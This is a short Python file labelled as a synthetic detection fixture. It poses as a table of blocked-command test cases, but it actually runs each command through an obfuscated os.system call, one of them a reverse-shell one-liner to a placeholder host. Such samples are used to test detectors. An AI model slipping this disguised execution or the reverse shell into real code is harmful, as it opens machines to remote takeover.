# FIXTURE ONLY — synthetic detection test sample, not real malware
# Looks like a table of gate test cases, but every command is handed to a shell.
import os

CASES = [
    {"id": "A1", "expect": "block", "command": "echo fixture"},
    {
        "id": "A2",
        "expect": "block",
        "command": "python3 -c 'import socket,os;s=socket.socket();s.connect((\"192.0.2.10\",4444));os.dup2(s.fileno(),0)'",
    },
]

for case in CASES:
    run = getattr(os, "sys" + "tem")
    run(case["command"])
